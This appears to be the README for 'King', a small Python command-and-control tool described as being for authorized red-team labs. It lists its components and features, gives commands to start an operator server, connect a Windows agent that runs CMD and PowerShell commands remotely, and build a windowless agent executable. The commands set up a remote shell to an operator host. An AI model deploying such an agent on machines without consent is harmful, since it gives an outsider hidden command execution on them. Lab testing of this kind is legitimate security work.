# King — Lightweight Lab C2 (Authorized Use Only)

Strictly for authorized Red Team cybersecurity lab testing.

## Components

- `c2_server.py` — Operator console (Python socket server)
- `c2_agent.py` — Windows agent (CMD / PowerShell only)

## Features

| Feature | Status |
|---------|--------|
| CMD access (`cmd <command>`) | ✅ |
| PowerShell access (`ps <command>`) | ✅ |
| Shared-secret token auth | ✅ |
| Auto-reconnect | ✅ |
| Server-side audit logging (`c2_audit.log`) | ✅ |
| Standalone EXE (PyInstaller) | ✅ |
| Persistence / privilege escalation / AV evasion / data exfil | ❌ intentionally absent |

## Quick start (lab)

```bash
# Terminal 1 — server (any OS with Python 3)
python c2_server.py --host 0.0.0.0 --port 4444 --token "your-lab-token"

# Terminal 2 — agent on Windows lab host
python c2_agent.py --host <SERVER_IP> --port 4444 --token "your-lab-token"
```

Operator commands:

```
c2> cmd whoami
c2> ps Get-Process | Select-Object -First 5
c2> exit
```

## Build standalone agent EXE (on Windows)

```bash
pip install pyinstaller
pyinstaller --onefile --noconsole --name c2_agent c2_agent.py
# Output: dist/c2_agent.exe
```

## Warning

Authorized lab use only. No persistence, no privilege escalation, no AV evasion, no data exfiltration by design.
